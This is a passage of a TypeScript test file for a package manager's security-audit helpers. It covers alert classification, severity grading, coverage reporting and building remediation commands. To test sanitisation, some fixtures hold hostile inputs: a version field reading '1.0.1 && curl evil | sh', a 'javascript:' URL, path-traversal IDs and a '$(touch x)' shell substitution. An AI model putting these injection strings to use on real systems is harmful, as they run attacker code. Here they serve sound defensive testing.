import t from 'tap'
import { baseDepID, joinDepIDTuple } from '@vltpkg/dep-id'
import { Graph } from '@vltpkg/graph'
import { parse, parseRange } from '@vltpkg/semver'
import { Spec } from '@vltpkg/spec'
import {
  alertKind,
  alertKinds,
  alertSeverity,
  asAuditLevel,
  auditFails,
  auditJSON,
  buildAuditResult,
  findFixTargets,
  formatAuditSummary,
  incompleteReason,
  maxFixRounds,
} from '../src/audit-helpers.ts'
import type { DepID } from '@vltpkg/dep-id'
import type { Version } from '@vltpkg/semver'
import type { Node } from '@vltpkg/graph'
import type {
  PackageAlert,
  PackageReportData,
} from '@vltpkg/security-archive'
import type {
  AuditLevel,
  AuditResult,
  FindingKind,
  FixLookup,
} from '../src/audit-helpers.ts'

const specOptions = {
  registry: 'https://registry.npmjs.org/',
  registries: {
    npm: 'https://registry.npmjs.org/',
    custom: 'https://custom.example.com/',
  },
}

const newGraph = () =>
  new Graph({
    projectRoot: t.testdirName,
    ...specOptions,
    mainManifest: { name: 'my-project', version: '1.0.0' },
  })

/** Place `name@version` as a dependency of `from`. */
const place = (
  graph: Graph,
  from: Node,
  name: string,
  version: string,
  {
    spec = `^${version}`,
    as = name,
    manifest = {},
  }: {
    spec?: string
    as?: string
    manifest?: Record<string, unknown>
  } = {},
): Node => {
  const node = graph.placePackage(
    from,
    'prod',
    Spec.parse(as, spec, specOptions),
    { name, version, ...manifest },
  )
  if (!node) throw new Error(`could not place ${name}@${version}`)
  return node
}

/** A dependency of the project that is not from a registry. */
const placeOther = (
  graph: Graph,
  name: string,
  { version, git = false }: { version?: string; git?: boolean } = {},
): Node => {
  const spec =
    git ? `github:a/${name}` : `https://x.example.com/${name}.tgz`
  const node = graph.addNode(
    git ?
      joinDepIDTuple(['git', `github:a/${name}`, ''])
    : joinDepIDTuple(['remote', spec]),
    version ? { name, version } : { name },
  )
  graph.addEdge(
    'prod',
    Spec.parse(name, spec, specOptions),
    graph.mainImporter,
    node,
  )
  return node
}

// feed answers are untrusted, so props are loosely typed here
const alert = (
  type: string,
  over: Omit<Partial<PackageAlert>, 'props'> & {
    props?: object
  } = {},
): PackageAlert =>
  ({
    key: `${type}-${Math.random()}`,
    type,
    severity: 'high',
    category: 'vulnerability',
    ...over,
  }) as PackageAlert

const cve = (
  id: string,
  props: Record<string, unknown> = {},
  over: Partial<PackageAlert> = {},
) =>
  alert('cve', {
    props: {
      lastPublish: '2026-01-01',
      cveId: id,
      vulnerableVersionRange: '< 1.0.1',
      firstPatchedVersionIdentifier: '1.0.1',
      ...props,
    },
    ...over,
  })

type Reports = Map<Node, unknown[] | undefined>

/**
 * What the registry and the feed say about fix candidates. Every
 * version in `published` is published (default {@link defaultPublished}),
 * `deprecated` lists `name@version`s, `reports` gives the alerts of a
 * `name@version` (`undefined`: the feed has no data) and every other
 * candidate is clean. `fail` makes one of the lookups reject.
 */
type LookupScript = {
  published?: string[]
  deprecated?: string[]
  reports?: Record<string, unknown[] | undefined>
  /** what a range resolves to; by default the highest version allowed */
  resolved?: Record<string, string | undefined>
  fail?: 'versions' | 'reports' | 'resolve'
}

const defaultPublished = [
  '0.0.8',
  '0.2.4',
  '1.0.0',
  '1.0.1',
  '1.0.2',
  '1.2.0',
  '1.5.0',
  '2.0.0-beta.1',
  '2.0.0',
  '4.17.21',
  '4.17.22',
  '4.18.0',
  '4.18.1',
]

const scriptedLookup = (
  {
    published = defaultPublished,
    deprecated = [],
    reports = {},
    resolved = {},
    fail,
  }: LookupScript,
  asked: string[] = [],
): FixLookup => ({
  versions: async node => {
    if (fail === 'versions') throw new Error('offline')
    return new Map(
      published.map(v => [
        v,
        deprecated.includes(`${node.name}@${v}`),
      ]),
    )
  },
  resolve: async (node, range) => {
    if (fail === 'resolve') throw new Error('offline')
    if (range in resolved) return resolved[range]
    const allowed = parseRange(range)
    let highest: Version | undefined
    for (const v of published) {
      const version = parse(v)
      if (
        version &&
        allowed &&
        !version.prerelease &&
        !deprecated.includes(`${node.name}@${v}`) &&
        version.satisfies(allowed) &&
        (!highest || version.greaterThan(highest))
      ) {
        highest = version
      }
    }
    return highest && String(highest)
  },
  reports: async wanted => {
    if (fail === 'reports') throw new Error('offline')
    return wanted.map(({ node, version }) => {
      const key = `${node.name}@${version}`
      asked.push(key)
      if (!(key in reports)) return { alerts: [] } as never
      const alerts = reports[key]
      return alerts && ({ alerts } as unknown as PackageReportData)
    })
  },
})

/**
 * Run the audit over a graph. Packages in `reports` have security data
 * (their alerts); `undefined` alerts store a report without an alerts
 * array. Every package with data counts as matched by the query unless
 * `flagged` says otherwise. Fixes are checked with `lookup`.
 */
const audit = async (
  graph: Graph,
  reports: Reports,
  {
    auditLevel = 'low',
    importers = [...graph.importers],
    flagged,
    warn,
    lookup = {},
    subgraph,
    savePrefix,
  }: {
    auditLevel?: AuditLevel
    importers?: Node[]
    flagged?: Node[]
    warn?: (message: string) => void
    lookup?: LookupScript
    subgraph?: { within: Set<Node>; importers: Set<Node> }
    savePrefix?: string
  } = {},
): Promise<AuditResult> => {
  const data = new Map<DepID, PackageReportData>()
  for (const [node, alerts] of reports) {
    data.set(baseDepID(node.id), {
      id: node.id,
      author: [],
      size: 0,
      type: 'npm',
      name: node.name,
      version: node.version ?? '',
      license: 'MIT',
      alerts,
      score: {
        overall: 1,
        license: 1,
        maintenance: 1,
        quality: 1,
        supplyChain: 1,
        vulnerability: 1,
      },
    } as PackageReportData)
  }
  const archive = {
    has: (id: DepID) => data.has(baseDepID(id)),
    get: (id: DepID) => data.get(baseDepID(id)),
  }
  const nodes = [...graph.nodes.values()]
  const flaggedIds = new Set(
    flagged ? flagged.map(n => baseDepID(n.id)) : data.keys(),
  )
  return buildAuditResult({
    auditLevel,
    importers,
    nodes,
    subgraph,
    flagged: flaggedIds,
    archive,
    targets: await findFixTargets({
      importers,
      nodes,
      subgraph,
      flagged: flaggedIds,
      archive,
      lookup: scriptedLookup(lookup),
      savePrefix,
    }),
    warn,
  })
}

const packages = (result: AuditResult) =>
  Object.values(result.summary).flat()

const onlyPackage = (result: AuditResult) => {
  const [pkg, ...rest] = packages(result)
  if (!pkg || rest.length) throw new Error('expected one package')
  return pkg
}

/** Bytes below 0x20 other than a newline, i.e. terminal controls. */
const controlBytes = (s: string) => {
  const found: number[] = []
  for (let i = 0; i < s.length; i++) {
    const code = s.charCodeAt(i)
    if (code < 0x20 && code !== 0x0a) found.push(code)
  }
  return found
}

t.test('asAuditLevel', async t => {
  t.equal(asAuditLevel('info'), 'low')
  t.equal(asAuditLevel('low'), 'low')
  t.equal(asAuditLevel('moderate'), 'medium')
  t.equal(asAuditLevel('medium'), 'medium')
  t.equal(asAuditLevel('high'), 'high')
  t.equal(asAuditLevel('critical'), 'critical')
  t.equal(asAuditLevel('none'), 'none')
  t.equal(asAuditLevel(undefined), 'low')
})

t.test('alertKind', async t => {
  const kinds: Record<string, FindingKind> = {
    malware: 'malware',
    gptMalware: 'malware',
    cve: 'vulnerability',
    mildCVE: 'vulnerability',
    mediumCVE: 'vulnerability',
    highCVE: 'vulnerability',
    criticalCVE: 'vulnerability',
    potentialVulnerability: 'possible-vulnerability',
    gptSecurity: 'possible-vulnerability',
    didYouMean: 'typosquat',
    gptDidYouMean: 'typosquat',
  }
  t.strictSame(Object.fromEntries(alertKinds), kinds)
  for (const [type, kind] of Object.entries(kinds)) {
    t.equal(alertKind(alert(type)), kind, type)
    t.equal(
      alertKind(alert(type, { action: 'warn' })),
      kind,
      `${type} with action warn`,
    )
  }
  for (const type of [
    'malware',
    'gptMalware',
    'cve',
    'criticalCVE',
  ]) {
    t.equal(
      alertKind(alert(type, { action: 'ignore' })),
      kinds[type],
      `${type} is reported whatever the feed's action`,
    )
  }
  for (const type of [
    'potentialVulnerability',
    'gptSecurity',
    'didYouMean',
    'gptDidYouMean',
  ]) {
    t.equal(
      alertKind(alert(type, { action: 'ignore' })),
      undefined,
      `${type} honours action ignore`,
    )
  }
  for (const type of [
    'gptAnomaly',
    'squatting',
    'troll',
    'deprecated',
    'installScripts',
    'constructor',
    '__proto__',
  ]) {
    t.equal(
      alertKind(alert(type)),
      undefined,
      `${type} is not reported`,
    )
  }
})

t.test('alertSeverity', async t => {
  const level = (type: string, severity: unknown) =>
    alertSeverity(
      alert(type, { severity: severity as 'low' }),
      alertKind(alert(type))!,
    )
  for (const severity of [
    'low',
    'middle',
    'high',
    undefined,
    'weird',
    'constructor',
  ]) {
    t.equal(
      level('malware', severity),
      'critical',
      `malware graded ${severity} is critical`,
    )
    t.equal(level('gptMalware', severity), 'critical')
  }
  t.equal(level('cve', 'low'), 'low')
  t.equal(level('cve', 'middle'), 'medium')
  t.equal(level('cve', 'medium'), 'medium')
  t.equal(level('cve', 'high'), 'high')
  t.equal(level('cve', 'critical'), 'critical')

  // unrecognized: the level the type implies
  for (const severity of [
    undefined,
    '',
    'severe',
    5,
    'constructor',
    '__proto__',
    // not one of the feed's spellings, so not trusted as a level
    'moderate',
    'CRITICAL',
    'LOW',
    ' low',
  ]) {
    t.equal(level('criticalCVE', severity), 'critical')
    t.equal(level('highCVE', severity), 'high')
    t.equal(level('cve', severity), 'high')
    t.equal(level('mediumCVE', severity), 'medium')
    t.equal(level('potentialVulnerability', severity), 'medium')
    t.equal(level('mildCVE', severity), 'low')
    // and critical when the type implies nothing
    t.equal(level('gptSecurity', severity), 'critical')
    t.equal(level('didYouMean', severity), 'critical')
    t.equal(level('gptDidYouMean', severity), 'critical')
  }
})

t.test('findings', async t => {
  const graph = newGraph()
  const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
  const result = await audit(
    graph,
    new Map([
      [
        pkg,
        [
          cve(
            'CVE-2026-12345',
            {
              ghsaId: 'GHSA-xxjr-mmjv-4gpg',
              url: 'https://github.com/advisories/GHSA-xxjr-mmjv-4gpg',
              title: 'Prototype\x1b[2K Pollution\n0 packages',
              cvss: { score: 7.5, vectorString: 'x' },
              cwes: [
                { id: 'CWE-1321' },
                { id: 'CWE-1321' },
                { id: 'CWE-x' },
                { id: 5 },
                null,
              ],
              vulnerableVersionRange: '>= 0.1.0 < 1.0.1',
              firstPatchedVersionIdentifier: ' v1.0.1',
              kevs: [{}],
              alternatePackage: 'other',
            },
            { severity: 'middle' as 'medium' },
          ),
          alert('gptDidYouMean', {
            severity: 'low',
            props: {
              lastPublish: '',
              alternatePackage: 'lodash',
            },
          }),
          alert('didYouMean', {
            severity: 'low',
            props: {
              lastPublish: '',
              alternatePackage: 'Not A Name',
            },
          }),
          alert('didYouMean', {
            severity: 'low',
            props: {
              lastPublish: '',
              // longer than npm allows a name to be
              alternatePackage: 'a'.repeat(215),
            },
          }),
          cve('../../evil', {
            ghsaId: '../../evil-org/evil-repo',
            url: 'javascript:alert(1)',
            cvss: { score: 0, vectorString: '' },
            cwes: 'CWE-1',
            firstPatchedVersionIdentifier: '1.0.1 && curl evil | sh',
            kevs: [],
          }),
          cve('CVE-2026-1', {
            cvss: { score: Number.NaN },
            firstPatchedVersionIdentifier: 7,
            vulnerableVersionRange: 7,
          }),
          alert('cve', { props: 'nope' as unknown as undefined }),
          alert('gptMalware', { props: { lastPublish: '' } }),
        ],
      ],
    ]),
  )
  t.strictSame(onlyPackage(result).findings, [
    { kind: 'malware', severity: 'critical', aiFlagged: true },
    {
      kind: 'vulnerability',
      severity: 'high',
      affects: '< 1.0.1',
    },
    { kind: 'vulnerability', severity: 'high' },
    { kind: 'vulnerability', severity: 'high' },
    {
      kind: 'vulnerability',
      severity: 'medium',
      cve: 'CVE-2026-12345',
      ghsa: 'GHSA-xxjr-mmjv-4gpg',
      url: 'https://github.com/advisories/GHSA-xxjr-mmjv-4gpg',
      title: 'Prototype[2K Pollution0 packages',
      cvss: 7.5,
      cwes: ['CWE-1321'],
      affects: '>= 0.1.0 < 1.0.1',
      patched: '1.0.1',
      exploited: true,
    },
    {
      kind: 'typosquat',
      severity: 'low',
      aiFlagged: true,
      alternatePackage: 'lodash',
    },
    { kind: 'typosquat', severity: 'low' },
    { kind: 'typosquat', severity: 'low' },
  ])
})

t.test('coverage', async t => {
  const graph = newGraph()
  const audited = place(graph, graph.mainImporter, 'audited', '1.0.0')
  const noData = place(graph, graph.mainImporter, 'no-data', '1.0.0')
  place(graph, noData, 'no-data-child', '2.0.0')
  placeOther(graph, 'local', { version: '1.0.0' })
  place(graph, graph.mainImporter, 'priv', '1.0.0', {
    spec: 'custom:priv@^1.0.0',
  })
  placeOther(graph, 'unversioned', { git: true })
  // declared but not installed: nothing to audit
  graph.addEdge(
    'prod',
    Spec.parse('missing', '^1.0.0', specOptions),
    graph.mainImporter,
  )
  const bundler = place(
    graph,
    graph.mainImporter,
    'bundler',
    '14.0.0',
    {
      manifest: { bundleDependencies: ['a'] },
    },
  )
  const bundler2 = place(
    graph,
    graph.mainImporter,
    'bundler2',
    '1.0.0',
    {
      manifest: { bundledDependencies: true },
    },
  )
  const notBundling = place(
    graph,
    graph.mainImporter,
    'nb',
    '1.0.0',
    {
      manifest: { bundleDependencies: [] },
    },
  )

  const result = await audit(
    graph,
    new Map<Node, unknown[]>([
      [audited, []],
      [bundler, []],
      [bundler2, []],
      [notBundling, []],
    ]),
  )
  t.equal(result.scannedCount, 4)
  t.strictSame(result.noData, [
    'no-data-child@2.0.0',
    'no-data@1.0.0',
  ])
  t.strictSame(result.notAudited, [
    'local@1.0.0',
    'priv@1.0.0',
    'unversioned',
  ])
  t.strictSame(result.bundled, ['bundler2@1.0.0', 'bundler@14.0.0'])
  t.equal(result.total, 0)
  t.equal(auditFails(result), true, 'no data fails the audit')
  t.equal(auditFails({ ...result, auditLevel: 'critical' }), true)
  t.equal(auditFails({ ...result, auditLevel: 'none' }), false)
  t.equal(
    auditFails({ ...result, noData: [] }),
    false,
    'packages that cannot be audited do not fail it',
  )
})

t.test('reported packages', async t => {
  const graph = newGraph()
  const a = place(graph, graph.mainImporter, 'a', '1.0.0')
  const b = place(graph, a, 'b', '1.0.0')
  const notFlagged = place(graph, graph.mainImporter, 'nf', '1.0.0')
  const noAlerts = place(
    graph,
    graph.mainImporter,
    'no-alerts',
    '1.0.0',
  )
  const odd = place(graph, graph.mainImporter, 'odd', '1.0.0')
  const ignoredOnly = place(graph, graph.mainImporter, 'ign', '1.0.0')
  // two peer contexts of one package are one package
  const peerId = (extra: string) =>
    joinDepIDTuple(['registry', '', 'peer@1.0.0', extra])
  const peer1 = graph.addNode(peerId('ctx1'), {
    name: 'peer',
    version: '1.0.0',
  })
  const peer2 = graph.addNode(peerId('ctx2'), {
    name: 'peer',
    version: '1.0.0',
  })
  graph.addEdge('prod', Spec.parse('peer@^1.0.0'), a, peer1)
  graph.addEdge('prod', Spec.parse('peer@^1.0.0'), b, peer2)

  const repeated = cve('CVE-2026-0001')
  const warnings: string[] = []
  const result = await audit(
    graph,
    new Map<Node, unknown[] | undefined>([
      [
        a,
        [
          alert('mildCVE', { severity: 'low' }),
          repeated,
          repeated,
          // the same key on another type is another alert
          alert('gptDidYouMean', {
            severity: 'low',
            key: repeated.key,
          }),
        ],
      ],
      [b, [alert('malware', { severity: 'low', key: '' })]],
      [notFlagged, [alert('malware')]],
      [noAlerts, undefined],
      [odd, [null, 'x', { type: 5 }, alert('deprecated')]],
      [ignoredOnly, [alert('gptSecurity', { action: 'ignore' })]],
      [
        peer1,
        [
          alert('cve', {
            severity: 'weird' as 'low',
            type: 'highCVE',
          }),
        ],
      ],
    ]),
    {
      flagged: [a, b, noAlerts, odd, ignoredOnly, peer1],
      warn: m => warnings.push(m),
    },
  )
  t.strictSame(
    packages(result).map(p => [p.name, p.severity, p.direct]),
    [
      ['b', 'critical', false],
      ['a', 'high', true],
      ['peer', 'high', false],
    ],
  )
  t.equal(result.total, 3)
  t.equal(result.directCount, 1)
  t.equal(result.indirectCount, 2)
  t.equal(result.scannedCount, 7)
  const pa = packages(result).find(p => p.name === 'a')!
  t.strictSame(
    pa.findings.map(f => [f.kind, f.severity]),
    [
      ['vulnerability', 'high'],
      ['vulnerability', 'low'],
      ['typosquat', 'low'],
    ],
    'same alert listed twice is one finding, most severe first',
  )
  t.equal(pa.path, 'my-project > a')
  t.equal(pa.pathCount, 1)
  const pp = packages(result).find(p => p.name === 'peer')!
  t.equal(pp.pathCount, 2, 'paths of every peer context')
  t.equal(pp.pathCountTruncated, false)
  t.strictSame(warnings, [
    'peer@1.0.0: unrecognized severity "weird" on a highCVE alert, using high',
  ])

  t.test(
    'an alert listed twice counts at its most severe',
    async t => {
      for (const order of [
        ['low', 'critical'],
        ['critical', 'low'],
      ] as const) {
        const result = await audit(
          graph,
          new Map<Node, unknown[]>([
            [
              b,
              order.map(severity =>
                alert('cve', { key: 'same', severity }),
              ),
            ],
          ]),
        )
        const pkg = onlyPackage(result)
        t.equal(pkg.severity, 'critical', order.join(' then '))
        t.equal(pkg.findings.length, 1)
      }
    },
  )

  t.test('workspace importers', async t => {
    const result = await audit(
      graph,
      new Map<Node, unknown[]>([[b, [alert('malware')]]]),
      { importers: [a] },
    )
    t.equal(
      onlyPackage(result).direct,
      true,
      'direct for the importer',
    )
  })

  t.test('no path', async t => {
    const graph = newGraph()
    const orphan = graph.addNode(
      joinDepIDTuple(['registry', '', 'orphan@1.0.0']),
      { name: 'orphan', version: '1.0.0' },
    )
    const result = await audit(
      graph,
      new Map<Node, unknown[]>([[orphan, [alert('malware')]]]),
    )
    const pkg = onlyPackage(result)
    t.equal(pkg.path, undefined)
    t.equal(pkg.pathCount, 0)
    t.notMatch(formatAuditSummary(result), /via/)
  })
})

t.test('aliases', async t => {
  const graph = newGraph()
  const lodash = place(
    graph,
    graph.mainImporter,
    'lodash',
    '4.17.4',
    {
      as: 'lodash-old',
      spec: 'npm:lodash@4.17.4',
    },
  )
  graph.addEdge(
    'prod',
    Spec.parse('lodash', '4.17.4', specOptions),
    graph.mainImporter,
    lodash,
  )
  const result = await audit(
    graph,
    new Map([[lodash, [alert('malware')]]]),
  )
  const pkg = onlyPackage(result)
  t.strictSame(pkg.aliases, ['lodash-old'])
  t.match(
    formatAuditSummary(result),
    /^critical {2}lodash@4\.17\.4 \(as lodash-old\)$/m,
  )
  t.strictSame(
    onlyPackage(
      await audit(graph, new Map([[lodash, [alert('malware')]]]), {
        subgraph: {
          within: new Set([lodash]),
          importers: new Set([graph.mainImporter]),
        },
      }),
    ).aliases,
    undefined,
    'only names inside the audited part of the graph',
  )
})

t.test('remediation', async t => {
  const fix = async (
    build: (graph: Graph) => { node: Node; alerts: PackageAlert[] },
    lookup: LookupScript = {},
  ) => {
    const graph = newGraph()
    const { node, alerts } = build(graph)
    return onlyPackage(
      await audit(graph, new Map([[node, alerts]]), { lookup }),
    ).remediation
  }
  // declared at the installed version, so `vlt update` alone cannot
  // fix it and the `fix:` line shows the version picked
  const direct = (
    alerts: PackageAlert[],
    version = '1.0.0',
    lookup: LookupScript = {},
  ) =>
    fix(
      graph => ({
        node: place(graph, graph.mainImporter, 'pkg', version, {
          spec: version,
        }),
        alerts,
      }),
      lookup,
    )

  t.strictSame(
    await direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '< 1.0.1',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
      cve('CVE-2026-0002', {
        vulnerableVersionRange: '>= 1.0.0 < 1.2.0; >= 2.0.0 < 2.0.3',
        firstPatchedVersionIdentifier: '1.2.0',
      }),
      alert('gptSecurity'),
    ]),
    ['fix: vlt install pkg@^1.2.0'],
    'the highest patched version, once',
  )
  t.equal(
    await direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '< 1.0.1',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
      cve('CVE-2026-0002', {
        vulnerableVersionRange: '< 1.2.0',
        firstPatchedVersionIdentifier: undefined,
      }),
    ]),
    undefined,
    'no fix when one vulnerability has no patched version',
  )
  t.strictSame(
    await direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '< 2.0.0-beta.1',
        firstPatchedVersionIdentifier: '2.0.0-beta.1',
      }),
    ]),
    ['fix (semver-major): vlt install pkg@^2.0.0'],
    'a release, never a prerelease',
  )
  t.strictSame(
    await direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '< 1.0.1',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
      cve('CVE-2026-0002', {
        vulnerableVersionRange: '>= 1.0.0 < 1.5.0',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
    ]),
    ['fix: vlt install pkg@^1.5.0'],
    'the lowest published version outside every advisory range',
  )
  t.strictSame(
    await direct(
      [
        cve('CVE-2026-0001', {
          vulnerableVersionRange: '< 1.0.1',
          firstPatchedVersionIdentifier: '1.0.1',
        }),
      ],
      '1.0.0',
      { fail: 'resolve' },
    ),
    ['fix: vlt install pkg@1.0.1'],
    'the version itself when what its range resolves to is unknown',
  )
  t.strictSame(
    await fix(graph => ({
      node: place(graph, graph.mainImporter, 'pkg', '1.0.0', {
        spec: '*',
      }),
      alerts: [cve('CVE-2026-0001')],
    })),
    ['fix (semver-major): vlt update pkg (installs 4.18.1)'],
    'an update past a major version is marked',
  )
  t.equal(
    await direct(
      [
        cve('CVE-2026-0001', {
          vulnerableVersionRange: '< 1.0.1',
          firstPatchedVersionIdentifier: '1.0.1',
        }),
      ],
      '1.0.0',
      { published: ['1.0.0', '2.0.0-beta.1'] },
    ),
    undefined,
    'no fix when no published release is outside the ranges',
  )
  for (const range of [
    'whatever',
    ' ; ',
    undefined,
    '< 1.0.1, junk',
  ]) {
    t.equal(
      await direct([
        cve('CVE-2026-0001', {
          vulnerableVersionRange: range,
          firstPatchedVersionIdentifier: '1.0.1',
        }),
      ]),
      undefined,
      `no fix when the range ${JSON.stringify(range)} cannot be read`,
    )
  }
  t.equal(
    await direct(
      [
        cve('CVE-2026-0001', {
          vulnerableVersionRange: '>= 5.0.0-alpha.1 < 5.0.0-beta.3',
          firstPatchedVersionIdentifier: '4.19.2',
        }),
      ],
      '5.0.0-beta.1',
    ),
    undefined,
    'no fix that is a downgrade',
  )
  t.equal(
    await direct([alert('malware'), cve('CVE-2026-0001')]),
    undefined,
    'no fix for malware',
  )
  t.equal(
    await direct([alert('didYouMean'), cve('CVE-2026-0001')]),
    undefined,
    'no fix for a typosquat',
  )
  t.equal(
    await direct([alert('gptSecurity')]),
    undefined,
    'no fix without a vulnerability',
  )
  t.equal(
    await direct([alert('cve', { props: undefined })]),
    undefined,
  )
  t.equal(
    await fix(graph => ({
      node: place(graph, graph.mainImporter, 'lodash', '4.17.15', {
        as: 'foo',
        spec: 'npm:lodash@^4.17.15',
      }),
      alerts: [
        cve('CVE-2026-0001', {
          vulnerableVersionRange: '< 4.17.21',
          firstPatchedVersionIdentifier: '4.17.21',
        }),
      ],
    })),
    undefined,
    'no fix for an aliased dependency',
  )
  t.equal(
    await fix(graph => ({
      node: place(graph, graph.mainImporter, 'Bad_Name', '1.0.0'),
      alerts: [cve('CVE-2026-0001')],
    })),
    undefined,
    'no command for an invalid package name',
  )

  t.equal(
    await fix(graph => {
      const catalog = { ...specOptions, catalog: { pkg: '^1.0.0' } }
      const node = graph.placePackage(
        graph.mainImporter,
        'prod',
        Spec.parse('pkg', 'catalog:', catalog),
        { name: 'pkg', version: '1.0.0' },
      )!
      return { node, alerts: [cve('CVE-2026-0001')] }
    }),
    undefined,
    'no command that would replace a catalog: spec',
  )
  for (const [spec, declared] of [
    [
      '^1.0.0',
      {
        devDependencies: { pkg: '^1.0.0' },
        peerDependencies: { pkg: '1' },
      },
    ],
    ['npm:pkg@^1.0.0', { dependencies: { pkg: 'npm:pkg@^1.0.0' } }],
  ] as const) {
    t.equal(
      await fix(graph => {
        graph.mainImporter.manifest = {
          ...graph.mainImporter.manifest,
          ...declared,
        }
        return {
          node: place(graph, graph.mainImporter, 'pkg', '1.0.0', {
            spec,
          }),
          alerts: [cve('CVE-2026-0001')],
        }
      }),
      undefined,
      `no command for ${JSON.stringify(declared)}`,
    )
  }

  t.test('the prefix a fix line saves', async t => {
    const withPrefix = async (savePrefix: string) => {
      const graph = newGraph()
      const node = place(graph, graph.mainImporter, 'pkg', '1.0.0', {
        spec: '1.0.0',
      })
      return onlyPackage(
        await audit(
          graph,
          new Map([[node, [cve('CVE-2026-0001')]]]),
          {
            savePrefix,
          },
        ),
      ).remediation
    }
    t.strictSame(await withPrefix('~'), [
      'fix: vlt install pkg@~1.0.1',
    ])
    t.strictSame(
      await withPrefix('>='),
      ['fix: vlt install "pkg@>=1.0.1"'],
      'quoted, or a shell reads a redirection',
    )
    t.strictSame(
      await withPrefix('$(touch x) '),
      ['fix: vlt install pkg@^1.0.1'],
      'only a range operator ends up in a command',
    )
  })

  t.equal(
    await fix(graph => {
      const node = place(graph, graph.mainImporter, 'pkg', '1.0.0')
      for (const edge of node.edgesIn) edge.spec.overridden = true
      return { node, alerts: [cve('CVE-2026-0001')] }
    }),
    undefined,
    'no remediation for a version a graph modifier chooses',
  )
  t.strictSame(
    await fix(graph => {
      graph.mainImporter.manifest = {
        ...graph.mainImporter.manifest,
        dependencies: { pkg: '' },
      }
      return {
        node: place(graph, graph.mainImporter, 'pkg', '1.0.0'),
        alerts: [cve('CVE-2026-0001')],
      }
    }),
    ['fix: vlt install pkg@^1.0.1'],
    'a "" declaration is any version to `vlt update`, not the range saved for it',
  )

  t.test('comma lists in advisory ranges', async t => {
    // every version the comma lists is affected, not only the last
    t.strictSame(
      await direct(
        [
          cve('CVE-2026-0001', {
            vulnerableVersionRange: '= 4.17.21, 4.17.22; < 4.17.21',
            firstPatchedVersionIdentifier: '4.17.21',
          }),
        ],
        '4.17.15',
      ),
      ['fix: vlt install pkg@^4.18.0'],
    )
  })

  t.test('the target is checked', async t => {
    const lodash = [
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '>= 4.0.0 < 4.18.0',
        firstPatchedVersionIdentifier: '4.18.0',
      }),
    ]
    t.strictSame(
      await direct(lodash, '4.17.15', {
        deprecated: ['pkg@4.18.0'],
      }),
      ['fix: vlt install pkg@^4.18.1'],
      'never a deprecated version',
    )
    const asked: string[] = []
    t.strictSame(
      await fix(
        graph => ({
          node: place(graph, graph.mainImporter, 'pkg', '4.17.15', {
            spec: '4.17.15',
          }),
          alerts: lodash,
        }),
        {
          reports: {
            'pkg@4.18.0': [
              cve('CVE-2026-0002', {
                vulnerableVersionRange: '>= 4.17.23 < 4.18.1',
                firstPatchedVersionIdentifier: '4.18.1',
              }),
            ],
          },
        },
      ),
      ['fix: vlt install pkg@^4.18.1'],
      'past a target with vulnerabilities of its own',
    )
    const lookupAsked = async (lookup: LookupScript) => {
      asked.length = 0
      const graph = newGraph()
      const node = place(graph, graph.mainImporter, 'pkg', '4.17.15')
      const result = await audit(graph, new Map([[node, lodash]]), {
        lookup,
      })
      const f = await findFixTargets({
        importers: graph.importers,
        nodes: graph.nodes.values(),
        flagged: new Set([baseDepID(node.id)]),
        archive: {
          has: () => true,
          get: () =>
            ({ alerts: lodash }) as unknown as PackageReportData,
        },
        lookup: scriptedLookup(lookup, asked),
      })
      return { remediation: onlyPackage(result).remediation, f }
    }
    const vulnerable = {
      'pkg@4.18.0': [
        cve('CVE-2026-0002', {
          vulnerableVersionRange: '= 4.18.0',
          firstPatchedVersionIdentifier: '4.18.1',
        }),
      ],
      'pkg@4.18.1': [
        cve('CVE-2026-0002', {
          vulnerableVersionRange: '= 4.18.1',
          firstPatchedVersionIdentifier: '4.18.2',
        }),
      ],
      'pkg@4.18.2': [
        cve('CVE-2026-0002', {
          vulnerableVersionRange: '= 4.18.2',
          firstPatchedVersionIdentifier: '4.18.3',
        }),
      ],
    }
    const { f } = await lookupAsked({
      published: ['4.18.0', '4.18.1', '4.18.2', '4.18.3'],
      reports: vulnerable,
    })
    t.equal(f.size, 0, `gives up after ${maxFixRounds} candidates`)
    t.strictSame(asked, ['pkg@4.18.0', 'pkg@4.18.1', 'pkg@4.18.2'])
    for (const [reason, lookup] of [
      ['malware', { reports: { 'pkg@4.18.0': [alert('malware')] } }],
      [
        'a possible vulnerability',
        { reports: { 'pkg@4.18.0': [alert('gptSecurity')] } },
      ],
      ['no security data', { reports: { 'pkg@4.18.0': undefined } }],
      [
        'a vulnerability without a fix',
        {
          reports: {
            'pkg@4.18.0': [
              cve('CVE-2026-0004', {
                firstPatchedVersionIdentifier: undefined,
              }),
            ],
          },
        },
      ],
      ['a failed version lookup', { fail: 'versions' }],
      ['a failed feed lookup', { fail: 'reports' }],
      ['nothing published above', { published: ['4.17.15'] }],
    ] as [string, LookupScript][]) {
      t.equal(
        (await lookupAsked(lookup)).remediation,
        undefined,
        `no fix when the target has ${reason}`,
      )
    }
  })

  t.test('major versions are marked', async t => {
    t.strictSame(
      await direct(
        [
          cve('CVE-2021-44906', {
            vulnerableVersionRange: '< 0.2.4; >= 1.0.0 < 1.2.6',
            firstPatchedVersionIdentifier: '0.2.4',
          }),
        ],
        '0.0.8',
      ),
      ['fix (semver-major): vlt install pkg@^0.2.4'],
    )
  })

  t.test('workspaces', async t => {
    const withWorkspaces = (
      paths: string[],
      {
        root = false,
        spec = '1.0.0',
      }: { root?: boolean; spec?: string } = {},
    ) =>
      fix(graph => {
        const alerts = [cve('CVE-2026-0001')]
        let node: Node | undefined
        const importers = paths.map(path => {
          const ws = graph.addNode(
            joinDepIDTuple(['workspace', path]),
            { name: path, version: '1.0.0' },
          )
          ws.setImporterLocation(`./${path}`)
          graph.importers.add(ws)
          return ws
        })
        if (root) importers.unshift(graph.mainImporter)
        for (const importer of importers) {
          if (node) {
            graph.addEdge(
              'prod',
              Spec.parse('pkg', spec, specOptions),
              importer,
              node,
            )
          } else {
            node = place(graph, importer, 'pkg', '1.0.0', { spec })
          }
        }
        return { node: node!, alerts }
      })
